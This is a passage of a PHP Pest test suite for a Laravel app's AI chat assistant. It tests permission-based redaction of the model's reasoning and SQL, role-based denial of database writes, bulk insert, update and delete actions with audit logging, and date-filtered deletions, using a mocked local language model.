
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT s.name AS supplier, COALESCE(SUM(c.total_price), 0) AS total_dh FROM charges c JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseGrounded),
    ]);

    $streamRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Donne-moi le total des charges par fournisseur',
        'locale' => 'fr',
    ]);
    $streamRes->assertStatus(200);
    $events = parseSseOutput($streamRes->streamedContent());

    $meta = collect($events)->firstWhere('event', 'meta');
    $thinkingEvents = array_values(array_filter($events, fn ($e) => $e['event'] === 'thinking'));
    $sqlEvents = array_values(array_filter($events, fn ($e) => $e['event'] === 'sql'));
    $done = collect($events)->firstWhere('event', 'done');

    expect($meta['data']['can_view_thinking'])->toBeFalse();
    expect($meta['data']['can_view_sql'])->toBeFalse();
    expect($thinkingEvents)->toHaveCount(0);
    expect($sqlEvents)->toHaveCount(0);
    expect($done['data']['answer'])->toContain('12 000.00 DH');
    expect($done['data']['reasoning'])->toBeNull();
    expect($done['data']['thinking_time'])->toBeNull();
    expect($done['data']['sqlQuery'])->toBeNull();
    expect($done['data']['metadata']['sqlQuery'])->toBeNull();
    expect($done['data']['metadata']['sqlDatasets'])->toBe([]);
    expect($done['data']['metadata']['thinking_time'])->toBeNull();
    expect($done['data']['message']['reasoning'])->toBeNull();
    expect($done['data']['message']['thinking_time'])->toBeNull();

    // 3. History reload & export keep thinking and SQL strictly redacted
    $convId = $done['data']['conversation_id'];
    $histRes = $this->getJson("/api/ai/conversations/{$convId}/messages")->assertOk();
    $histAgent = collect($histRes->json('messages'))->firstWhere('role', 'agent');
    expect($histAgent['reasoning'])->toBeNull();
    expect($histAgent['thinking_time'])->toBeNull();
    expect($histAgent['metadata']['sqlQuery'])->toBeNull();
    expect($histAgent['metadata']['sqlDatasets'])->toBe([]);

    $exportRes = $this->getJson("/api/ai/conversations/{$convId}/export")->assertOk();
    $expAgent = collect($exportRes->json('messages'))->firstWhere('role', 'agent');
    expect($expAgent['reasoning'])->toBeNull();
    expect($expAgent['thinking_time'])->toBeNull();
    expect($expAgent['metadata']['sqlQuery'])->toBeNull();
    expect($expAgent['metadata']['sqlDatasets'])->toBe([]);

    // Internal DB still persisted reasoning + sqlQuery cleanly for audit integrity
    $dbAgent = ChatMessage::find($histAgent['id']);
    expect($dbAgent->decoded_reasoning)->toContain('Secret chain of thought');
    expect($dbAgent->metadata['sqlQuery'])->toContain('SELECT');

    // 4. Non-stream /api/ai/chat applies identical redaction
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT s.name AS supplier, COALESCE(SUM(c.total_price), 0) AS total_dh FROM charges c JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name'),
        new PsrResponse(200, ['Content-Type' => 'application/json'], json_encode([
            'model' => 'qwen/qwen3.8-27b',
            'choices' => [[
                'index' => 0,
                'message' => [
                    'role' => 'assistant',
                    'reasoning_content' => 'Non-stream secret reasoning',
                    'content' => 'Charges = 12 000.00 DH.',
                ],
                'finish_reason' => 'stop',
            ]],
        ])),
    ]);

    $this->postJson('/api/ai/chat', [
        'message' => 'Total charges par fournisseur',
        'locale' => 'fr',
    ])->assertOk()
        ->assertJsonPath('reasoning', null)
        ->assertJsonPath('thinking_time', null)
        ->assertJsonPath('sqlQuery', null)
        ->assertJsonPath('metadata.sqlQuery', null)
        ->assertJsonPath('answer', 'Charges = 12 000.00 DH.');
});

test('enforces selective ai.view_thinking and ai.view_sql role grants independently while Super Admin sees both', function () {
    $cat = ChargeCategory::create(['name' => 'Frais', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Ocean Sud']);
    Charge::create([
        'date' => '2026-11-21',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 8500.00,
        'total_weight' => 700.00,
    ]);

    $sql = 'SELECT s.name AS supplier, COALESCE(SUM(c.total_price), 0) AS total_dh FROM charges c JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name';
    $makeStreamMocks = function () use ($sql) {
        $sse = buildSseStreamBody([
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['reasoning_content' => 'Verified reasoning steps']]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Total charges: **8 500.00 DH**.']]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
        ]);
        return [
            makeModelsResponse(),
            makeChatCompletionJson($sql),
            new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sse),
        ];
    };

    // 1. User with ONLY ai.view_thinking receives thinking SSE + reasoning, while SQL stays redacted
    $thinkingRole = Role::create([
        'name' => 'Thinking Only',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'ai.view_thinking'],
    ]);
    $thinkingUser = User::factory()->create(['role_id' => $thinkingRole->id, 'is_active' => true]);
    Sanctum::actingAs($thinkingUser);

    bindMockedLmStudio([makeModelsResponse()]);
    $this->getJson('/api/ai/models')
        ->assertOk()
        ->assertJsonPath('can_view_thinking', true)
        ->assertJsonPath('can_view_sql', false);

    bindMockedLmStudio($makeStreamMocks());
    $resThink = $this->post('/api/ai/chat/stream', ['message' => 'Total charges par fournisseur', 'locale' => 'fr']);
    $resThink->assertStatus(200);
    $evThink = parseSseOutput($resThink->streamedContent());

    expect(array_values(array_filter($evThink, fn ($e) => $e['event'] === 'thinking')))->not->toBeEmpty();
    expect(array_values(array_filter($evThink, fn ($e) => $e['event'] === 'sql')))->toHaveCount(0);
    $doneThink = collect($evThink)->firstWhere('event', 'done');
    expect($doneThink['data']['reasoning'])->toContain('Verified reasoning steps');
    expect($doneThink['data']['thinking_time'])->not->toBeNull();
    expect($doneThink['data']['sqlQuery'])->toBeNull();
    expect($doneThink['data']['metadata']['sqlQuery'])->toBeNull();

    // History also exposes reasoning while redacting sqlQuery
    $thinkConv = $doneThink['data']['conversation_id'];
    $thinkMsgs = $this->getJson("/api/ai/conversations/{$thinkConv}/messages")->assertOk()->json('messages');
    $thinkAgent = collect($thinkMsgs)->firstWhere('role', 'agent');
    expect($thinkAgent['reasoning'])->toContain('Verified reasoning steps');
    expect($thinkAgent['metadata']['sqlQuery'])->toBeNull();

    // 2. User with ONLY ai.view_sql receives sql SSE + sqlQuery, while thinking stays redacted
    $sqlRole = Role::create([
        'name' => 'SQL Only',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'ai.view_sql'],
    ]);
    $sqlUser = User::factory()->create(['role_id' => $sqlRole->id, 'is_active' => true]);
    Sanctum::actingAs($sqlUser);

    bindMockedLmStudio([makeModelsResponse()]);
    $this->getJson('/api/ai/models')
        ->assertOk()
        ->assertJsonPath('can_view_thinking', false)
        ->assertJsonPath('can_view_sql', true);

    bindMockedLmStudio($makeStreamMocks());
    $resSql = $this->post('/api/ai/chat/stream', ['message' => 'Total charges par fournisseur', 'locale' => 'fr']);
    $resSql->assertStatus(200);
    $evSql = parseSseOutput($resSql->streamedContent());

    expect(array_values(array_filter($evSql, fn ($e) => $e['event'] === 'thinking')))->toHaveCount(0);
    expect(array_values(array_filter($evSql, fn ($e) => $e['event'] === 'sql')))->not->toBeEmpty();
    $doneSql = collect($evSql)->firstWhere('event', 'done');
    expect($doneSql['data']['reasoning'])->toBeNull();
    expect($doneSql['data']['thinking_time'])->toBeNull();
    expect($doneSql['data']['sqlQuery'])->toContain('SELECT');
    expect($doneSql['data']['metadata']['sqlQuery'])->toContain('SELECT');

    // 3. Super Admin sees BOTH thinking and SQL
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    bindMockedLmStudio($makeStreamMocks());
    $resAdmin = $this->post('/api/ai/chat/stream', ['message' => 'Total charges par fournisseur', 'locale' => 'fr']);
    $resAdmin->assertStatus(200);
    $evAdmin = parseSseOutput($resAdmin->streamedContent());

    expect(array_values(array_filter($evAdmin, fn ($e) => $e['event'] === 'thinking')))->not->toBeEmpty();
    expect(array_values(array_filter($evAdmin, fn ($e) => $e['event'] === 'sql')))->not->toBeEmpty();
    $doneAdmin = collect($evAdmin)->firstWhere('event', 'done');
    expect($doneAdmin['data']['reasoning'])->toContain('Verified reasoning steps');
    expect($doneAdmin['data']['sqlQuery'])->toContain('SELECT');
});

test('manages ai.view_thinking and ai.view_sql permissions dynamically via RoleController and exposes updates on /api/me', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. Role index lists new permissions cleanly
    $indexRes = $this->getJson('/api/admin/roles')->assertOk();
    expect($indexRes->json('all_permissions'))->toContain('ai.view_thinking', 'ai.view_sql');
    expect($indexRes->json('permission_groups.ai_prompt'))
        ->toContain('ai.view_thinking', 'ai.view_sql');

    // 2. Super Admin creates a non-super-admin role without ai.view_thinking / ai.view_sql
    $createRes = $this->postJson('/api/admin/roles', [
        'name' => 'Financial Analyst',
        'is_super_admin' => false,
        'permissions' => ['dashboard.view', 'ai_prompt.view', 'charges.view'],
    ])->assertStatus(201);

    $roleId = (int) $createRes->json('role.id');
    $analyst = User::factory()->create(['role_id' => $roleId, 'is_active' => true]);

    Sanctum::actingAs($analyst);
    $this->getJson('/api/me')
        ->assertOk()
        ->assertJsonPath('user.can_view_ai_thinking', false)
        ->assertJsonPath('user.can_view_ai_sql', false);

    // 3. Super Admin updates role to enable both -> /api/me reflects grant immediately
    Sanctum::actingAs($admin);
    $this->putJson("/api/admin/roles/{$roleId}", [
        'name' => 'Financial Analyst',
        'is_super_admin' => false,
        'permissions' => ['dashboard.view', 'ai_prompt.view', 'charges.view', 'ai.view_thinking', 'ai.view_sql'],
    ])->assertOk();

    Sanctum::actingAs($analyst->fresh());
    $this->getJson('/api/me')
        ->assertOk()
        ->assertJsonPath('user.can_view_ai_thinking', true)
        ->assertJsonPath('user.can_view_ai_sql', true);
});

test('normalizes camelCase typo forntightActivities to fortnight_activities for 10-row bulk insert and enforces workforce permission grants and denials', function () {
    $aiDb = app(AiDatabaseService::class);
    expect($aiDb->resolveTableName('forntightActivities'))->toBe('fortnight_activities');

    $w1 = Workforce::create(['full_name' => 'Worker Typo A', 'matricule' => 'WT-01', 'sex' => 'male', 'daily_price' => 150.00]);
    $w2 = Workforce::create(['full_name' => 'Worker Typo B', 'matricule' => 'WT-02', 'sex' => 'female', 'daily_price' => 160.00]);
    $section = Section::create(['name' => 'Conditionnement Typo', 'daily_price' => 150.00]);

    $rows = [];
    for ($day = 1; $day <= 5; $day++) {
        $date = sprintf('2026-11-%02d', $day);
        $rows[] = ['workforce_id' => $w1->id, 'section_id' => $section->id, 'date' => $date, 'fortnight_period' => 'Q1', 'price' => 150.00];
        $rows[] = ['workforce_id' => $w2->id, 'section_id' => $section->id, 'date' => $date, 'fortnight_period' => 'Q1', 'price' => 160.00];
    }

    // 1. User authorized via workforce.create executes stream proposal with camelCase typo table cleanly
    Event::fake([ModelChanged::class]);
    $wfCreateRole = Role::create([
        'name' => 'Workforce Creator',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'workforce.view', 'workforce.create'],
    ]);
    $wfUser = User::factory()->create(['role_id' => $wfCreateRole->id, 'is_active' => true]);
    Sanctum::actingAs($wfUser);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'table' => 'forntightActivities',
            'summary' => 'Insert 10 fortnight activity records',
            'records' => $rows,
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody([
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Ready to insert 10 rows into fortnight_activities.']]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
        ])),
    ]);

    $stream = $this->post('/api/ai/chat/stream', [
        'message' => 'create forntightActivities dummy data for 10 records and insert it to database',
        'locale' => 'en',
    ]);
    $stream->assertStatus(200);
    $events = parseSseOutput($stream->streamedContent());
    $action = collect($events)->firstWhere('event', 'action');

    expect($action['data']['valid'])->toBeTrue();
    expect($action['data']['table'])->toBe('fortnight_activities');
    expect($action['data']['records'])->toHaveCount(10);

    $exec = $this->postJson('/api/ai/actions/execute', [
        'action' => $action['data'],
    ])->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('table', 'fortnight_activities')
        ->assertJsonPath('affected_count', 10)
        ->assertJsonPath('snackbar.affected_count', 10);

    expect($exec->json('affected_ids'))->toHaveCount(10);
    expect(FortnightActivity::count())->toBe(10);
    Event::assertDispatched(ModelChanged::class, fn (ModelChanged $e) => $e->model === 'FortnightActivity' && $e->action === 'created');

    // 2. Non-write role (workforce.view only) is denied 403 even on workforce.fortnight/forntightActivities
    $readOnlyRole = Role::create([
        'name' => 'Workforce Reader',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'workforce.view'],
    ]);
    $readOnlyUser = User::factory()->create(['role_id' => $readOnlyRole->id, 'is_active' => true]);
    Sanctum::actingAs($readOnlyUser);

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'forntightActivities',
            'records' => [['workforce_id' => $w1->id, 'section_id' => $section->id, 'date' => '2026-11-16', 'fortnight_period' => 'Q2', 'price' => 150.00]],
        ],
    ])->assertStatus(403)
        ->assertJsonPath('success', false)
        ->assertJsonPath('permission_denied', true)
        ->assertJsonPath('required_permission', 'workforce.fortnight')
        ->assertJsonPath('role_name', 'Workforce Reader');
});

test('enforces /admin/users Role RBAC over stale users.allowed_ai_crud for charges and detail_charges aliases including recalculateTotals reset to zero', function () {
    $cat = ChargeCategory::create(['name' => 'Poisson Achat RBAC', 'is_allow_negative' => false]);
    $detailCat = DetailChargeCategory::create([
        'name_fr' => 'Matiere Premiere RBAC',
        'name_en' => 'Raw Material RBAC',
        'name_es' => 'Materia Prima RBAC',
        'charge_category_id' => $cat->id,
    ]);
    $sup = Supplier::create(['name' => 'Fournisseur RBAC']);

    $role = Role::create([
        'name' => 'Charges Manager',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'charges.view', 'charges.create', 'charges.edit', 'charges.delete'],
    ]);

    // Explicitly populate legacy stale 9-model users.allowed_ai_crud WITHOUT DetailCharge or Charge write
    $user = User::factory()->create([
        'role_id' => $role->id,
        'is_active' => true,
        'allowed_ai_crud' => [
            'Charge' => ['view'],
            'Shipping' => ['view'],
            'Production' => ['view'],
            'Warehouse' => ['view'],
            'Workforce' => ['view'],
            'Supplier' => ['view'],
            'Client' => ['view'],
            'Truck' => ['view'],
            'Ship' => ['view'],
        ],
    ]);
    Sanctum::actingAs($user);

    // 1. Create Charge via Role RBAC (charges.create)
    $chargeExec = $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'charges',
            'records' => [[
                'date' => '2026-11-22',
                'charge_category_id' => $cat->id,
                'supplier_id' => $sup->id,
                'total_price' => 0,
                'total_weight' => 0,
            ]],
        ],
    ])->assertOk()->assertJsonPath('success', true);
    $chargeId = (int) $chargeExec->json('record_id');

    // 2. Insert 2 DetailCharges using natural alias "charge article" -> recalculates parent Charge totals
    $dcInsert = $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'charge article',
            'records' => [
                ['charge_id' => $chargeId, 'detail_charge_category_id' => $detailCat->id, 'article_description' => 'Sardine Lot A', 'weight' => 100.00, 'unit_price' => 12.00],
                ['charge_id' => $chargeId, 'detail_charge_category_id' => $detailCat->id, 'article_description' => 'Maquereau Lot B', 'weight' => 50.00, 'unit_price' => 20.00],
            ],
        ],
    ])->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('table', 'detail_charges')
        ->assertJsonPath('affected_count', 2);

    $dcIds = $dcInsert->json('affected_ids');
    expect($dcIds)->toHaveCount(2);

    $chargeAfterInsert = Charge::find($chargeId)->fresh();
    expect((float) $chargeAfterInsert->total_weight)->toBe(150.00);
    expect((float) $chargeAfterInsert->total_price)->toBe(2200.00);

    // 3. Per-record bulk update on detail_charges + parent Charge recalculates
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'detail_charges',
            'records' => [
                ['id' => $dcIds[0], 'weight' => 120.00, 'unit_price' => 10.00],
                ['id' => $dcIds[1], 'weight' => 80.00, 'unit_price' => 15.00],
            ],
        ],
    ])->assertOk()->assertJsonPath('affected_count', 2);

    $chargeAfterUpdate = Charge::find($chargeId)->fresh();
    expect((float) $chargeAfterUpdate->total_weight)->toBe(200.00);
    expect((float) $chargeAfterUpdate->total_price)->toBe(2400.00);

    // 4. Delete ALL articles on that Charge -> Charge::recalculateTotals() resets totals cleanly to 0.00
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'delete',
            'table' => 'charge article',
            'where' => ['charge_id' => $chargeId],
        ],
    ])->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('table', 'detail_charges')
        ->assertJsonPath('affected_count', 2);

    expect(DetailCharge::where('charge_id', $chargeId)->count())->toBe(0);
    $chargeAfterZero = Charge::find($chargeId)->fresh();
    expect((float) $chargeAfterZero->total_weight)->toBe(0.0);
    expect((float) $chargeAfterZero->total_price)->toBe(0.0);
    expect((float) $chargeAfterZero->tva_amount)->toBe(0.0);
    expect((float) $chargeAfterZero->total_ttc)->toBe(0.0);

    // 5. Delete the charge itself via charges.delete
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'charges', 'id' => $chargeId],
    ])->assertOk()->assertJsonPath('affected_count', 1);
    expect(Charge::find($chargeId))->toBeNull();
});

test('denies charge and detail_charge mutations with 403 when role grants only charges.view', function () {
    $cat = ChargeCategory::create(['name' => 'Cat View Only', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Sup View Only']);
    $charge = Charge::create([
        'date' => '2026-11-22',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 500,
        'total_weight' => 50,
    ]);

    $viewOnlyRole = Role::create([
        'name' => 'Charges Observer',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'charges.view'],
    ]);
    $observer = User::factory()->create(['role_id' => $viewOnlyRole->id, 'is_active' => true]);
    Sanctum::actingAs($observer);

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'charges',
            'records' => [['date' => '2026-11-22', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 100, 'total_weight' => 10]],
        ],
    ])->assertStatus(403)
        ->assertJsonPath('permission_denied', true)
        ->assertJsonPath('required_permission', 'charges.create')
        ->assertJsonPath('role_name', 'Charges Observer');

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'charges',
            'where' => ['id' => $charge->id],
            'data' => ['description' => 'Blocked edit'],
        ],
    ])->assertStatus(403)
        ->assertJsonPath('permission_denied', true)
        ->assertJsonPath('required_permission', 'charges.edit')
        ->assertJsonPath('role_name', 'Charges Observer');

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'delete',
            'table' => 'detail_charges',
            'where' => ['charge_id' => $charge->id],
        ],
    ])->assertStatus(403)
        ->assertJsonPath('permission_denied', true)
        ->assertJsonPath('required_permission', 'charges.delete')
        ->assertJsonPath('role_name', 'Charges Observer');
});

test('supports bulk insert, uniform and per-row update, four bulk delete selectors, invoiced charge immutability, and ModelChanged snackbar payloads', function () {
    Event::fake([ModelChanged::class]);
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. Bulk insert 10 rows + ModelChanged + snackbar assertions
    $bulkRows = [];
    for ($i = 1; $i <= 10; $i++) {
        $bulkRows[] = [
            'name_fr' => "Charge Fixe {$i}",
            'name_en' => "Static Charge {$i}",
            'amount' => 100.00 * $i,
            'date_range_type' => 'ongoing',
            'is_active' => true,
        ];
    }

    $insRes = $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'insert', 'table' => 'static_charges', 'records' => $bulkRows],
    ])->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('affected_count', 10)
        ->assertJsonPath('snackbar.action', 'insert')
        ->assertJsonPath('snackbar.affected_count', 10)
        ->assertJsonPath('snackbar.table', 'static_charges');

    $ids = $insRes->json('affected_ids');
    expect($ids)->toHaveCount(10);
    Event::assertDispatched(ModelChanged::class, fn (ModelChanged $e) => $e->model === 'StaticCharge' && $e->action === 'created' && ($e->recordData['affected_count'] ?? 0) === 10);

    // 2. Uniform update via ids list
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'static_charges',
            'ids' => [$ids[0], $ids[1]],
            'data' => ['amount' => 777.00],
        ],
    ])->assertOk()
        ->assertJsonPath('affected_count', 2)
        ->assertJsonPath('snackbar.affected_count', 2);

    expect((float) StaticCharge::find($ids[0])->amount)->toBe(777.0);
    expect((float) StaticCharge::find($ids[1])->amount)->toBe(777.0);

    // 3. Per-record bulk update via records: [{id, ...}]
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'static_charges',
            'records' => [
                ['id' => $ids[2], 'amount' => 888.00],
                ['id' => $ids[3], 'amount' => 999.00],
            ],
        ],
    ])->assertOk()
        ->assertJsonPath('affected_count', 2)
        ->assertJsonPath('snackbar.affected_count', 2);

    expect((float) StaticCharge::find($ids[2])->amount)->toBe(888.0);
    expect((float) StaticCharge::find($ids[3])->amount)->toBe(999.0);

    // 4. Bulk delete via all 4 selector styles (ids array, where.id array, comma string, records[].id)
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'ids' => [$ids[0], $ids[1]]],
    ])->assertOk()->assertJsonPath('affected_count', 2)->assertJsonPath('snackbar.affected_count', 2);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'where' => ['id' => [$ids[2], $ids[3]]]],
    ])->assertOk()->assertJsonPath('affected_count', 2)->assertJsonPath('snackbar.affected_count', 2);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'where' => ['id' => "{$ids[4]},{$ids[5]}"]],
    ])->assertOk()->assertJsonPath('affected_count', 2)->assertJsonPath('snackbar.affected_count', 2);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'records' => [['id' => $ids[6]], ['id' => $ids[7]]]],
    ])->assertOk()->assertJsonPath('affected_count', 2)->assertJsonPath('snackbar.affected_count', 2);

    expect(StaticCharge::whereIn('id', array_slice($ids, 0, 8))->count())->toBe(0);
    Event::assertDispatched(ModelChanged::class, fn (ModelChanged $e) => $e->model === 'StaticCharge' && $e->action === 'deleted' && ($e->recordData['affected_count'] ?? 0) === 2);

    // 5. Invoiced charge and its child detail_charges are immutable (422)
    $cat = ChargeCategory::create(['name' => 'Cat Invoiced', 'is_allow_negative' => false]);
    $detailCat = DetailChargeCategory::create(['name_fr' => 'Art Facture', 'charge_category_id' => $cat->id]);
    $sup = Supplier::create(['name' => 'Sup Invoiced']);
    $inv = SupplierInvoice::create([
        'date' => '2026-11-22',
        'supplier_id' => $sup->id,
        'tracking_numbers' => ['FAC-INV-LOCK'],
        'total_price' => 1000,
        'total_weight' => 100,
    ]);
    $lockedCharge = Charge::create([
        'date' => '2026-11-22',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'invoice_id' => $inv->id,
        'total_price' => 1000,
        'total_weight' => 100,
    ]);
    $lockedDetail = DetailCharge::create([
        'charge_id' => $lockedCharge->id,
        'detail_charge_category_id' => $detailCat->id,
        'weight' => 100,
        'unit_price' => 10,
        'total_price' => 1000,
    ]);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'update', 'table' => 'charges', 'where' => ['id' => $lockedCharge->id], 'data' => ['description' => 'Should fail']],
    ])->assertStatus(422)->assertJsonPath('success', false);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'charges', 'id' => $lockedCharge->id],
    ])->assertStatus(422)->assertJsonPath('success', false);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'detail_charges', 'id' => $lockedDetail->id],
    ])->assertStatus(422)->assertJsonPath('success', false);

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'insert', 'table' => 'detail_charges', 'records' => [['charge_id' => $lockedCharge->id, 'detail_charge_category_id' => $detailCat->id, 'weight' => 10, 'unit_price' => 10]]],
    ])->assertStatus(422)->assertJsonPath('success', false);
});

test('supports unlimited >100 row bulk insert, uniform update, per-row update, and delete with accurate ModelChanged AuditLog and snackbar', function () {
    Event::fake([ModelChanged::class]);
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. Bulk insert 150 rows (> legacy 100-row limit)
    $bulkRows = [];
    for ($i = 1; $i <= 150; $i++) {
        $bulkRows[] = [
            'name_fr' => "Charge Illimitée {$i}",
            'name_en' => "Unlimited Charge {$i}",
            'amount' => 100.00 + $i,
            'date_range_type' => 'ongoing',
            'is_active' => true,
        ];
    }

    $insRes = $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'insert', 'table' => 'static_charges', 'records' => $bulkRows],
    ])->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('affected_count', 150)
        ->assertJsonPath('snackbar.affected_count', 150)
        ->assertJsonPath('snackbar.table', 'static_charges');

    $ids = $insRes->json('affected_ids');
    expect($ids)->toHaveCount(150);
    expect(StaticCharge::count())->toBe(150);
    expect(AuditLog::where('auditable_type', 'StaticCharge')->where('action', 'created')->count())->toBe(150);
    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e): bool {
        return $e->model === 'StaticCharge'
            && $e->action === 'created'
            && ($e->recordData['is_bulk'] ?? false) === true
            && ($e->recordData['affected_count'] ?? 0) === 150;
    });

    // 2. Uniform bulk update across all 150 rows via where $in
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'static_charges',
            'where' => ['id' => ['$in' => $ids]],
            'data' => ['amount' => 750.00],
        ],
    ])->assertOk()
        ->assertJsonPath('affected_count', 150)
        ->assertJsonPath('snackbar.affected_count', 150);

    expect(StaticCharge::where('amount', 750.00)->count())->toBe(150);
    expect(AuditLog::where('auditable_type', 'StaticCharge')->where('action', 'updated')->count())->toBe(150);
    Event::assertDispatched(ModelChanged::class, fn (ModelChanged $e) => $e->model === 'StaticCharge' && $e->action === 'updated' && ($e->recordData['affected_count'] ?? 0) === 150);

    // 3. Per-record update across 120 rows
    $perRowUpdates = [];
    for ($i = 0; $i < 120; $i++) {
        $perRowUpdates[] = ['id' => $ids[$i], 'amount' => 900.00 + $i];
    }
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'static_charges',
            'records' => $perRowUpdates,
        ],
    ])->assertOk()
        ->assertJsonPath('affected_count', 120)
        ->assertJsonPath('snackbar.affected_count', 120);

    expect((float) StaticCharge::find($ids[0])->amount)->toBe(900.0);
    expect((float) StaticCharge::find($ids[119])->amount)->toBe(1019.0);
    expect((float) StaticCharge::find($ids[149])->amount)->toBe(750.0);

    // 4. Bulk delete all 150 rows
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'delete',
            'table' => 'static_charges',
            'where' => ['id' => ['in' => $ids]],
        ],
    ])->assertOk()
        ->assertJsonPath('affected_count', 150)
        ->assertJsonPath('snackbar.affected_count', 150);

    expect(StaticCharge::count())->toBe(0);
    expect(AuditLog::where('auditable_type', 'StaticCharge')->where('action', 'deleted')->count())->toBe(150);
    Event::assertDispatched(ModelChanged::class, fn (ModelChanged $e) => $e->model === 'StaticCharge' && $e->action === 'deleted' && ($e->recordData['affected_count'] ?? 0) === 150);
});

test('supports $gte/$lte, between, from/to, and YYYY-MM date filters on fortnight_activities without touching adjacent months and round-trips Confirm', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $worker = Workforce::create(['full_name' => 'Filter Worker', 'matricule' => 'FW-01', 'sex' => 'male', 'daily_price' => 150.00]);
    $section = Section::create(['name' => 'Filter Section', 'daily_price' => 150.00]);

    // Seed Oct (2), Nov (18), Dec (2)
    foreach (['2026-10-05', '2026-10-20'] as $d) {
        FortnightActivity::create(['workforce_id' => $worker->id, 'section_id' => $section->id, 'date' => $d, 'fortnight_period' => (int) date('j', strtotime($d)) <= 15 ? 'Q1' : 'Q2', 'price' => 150.00]);
    }
    for ($day = 1; $day <= 18; $day++) {
        $d = sprintf('2026-11-%02d', $day);
        FortnightActivity::create(['workforce_id' => $worker->id, 'section_id' => $section->id, 'date' => $d, 'fortnight_period' => $day <= 15 ? 'Q1' : 'Q2', 'price' => 150.00]);
    }
    foreach (['2026-12-03', '2026-12-19'] as $d) {
        FortnightActivity::create(['workforce_id' => $worker->id, 'section_id' => $section->id, 'date' => $d, 'fortnight_period' => (int) date('j', strtotime($d)) <= 15 ? 'Q1' : 'Q2', 'price' => 150.00]);
    }
    expect(FortnightActivity::count())->toBe(22);

    // 1. Stream proposal with Mongo-style $gte/$lte -> pending action reports exact affected_count = 18 BEFORE Confirm
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'delete',
            'table' => 'fortnight_activities',
            'summary' => 'Delete all November 2026 fortnight activities',
